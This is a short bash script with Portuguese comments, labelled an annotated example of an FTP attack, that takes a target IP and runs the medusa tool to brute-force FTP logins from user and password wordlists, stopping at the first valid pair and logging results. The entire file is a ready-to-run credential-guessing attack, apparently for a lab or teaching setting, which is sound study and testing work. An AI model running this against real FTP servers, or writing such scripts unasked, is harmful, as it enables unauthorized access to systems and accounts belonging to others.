#!/bin/bash
# Exemplo comentado de ataque FTP — uso: ./ataque_ftp.sh <IP_ALVO>
ALVO=${1:?"Uso: $0 <IP_ALVO>"}
cd "$(dirname "$0")/.."
medusa -h "$ALVO" \
       -U wordlists/users.txt \
       -P wordlists/pass.txt \
       -M ftp -t 4 -f \
       -O logs/ftp_attack.log
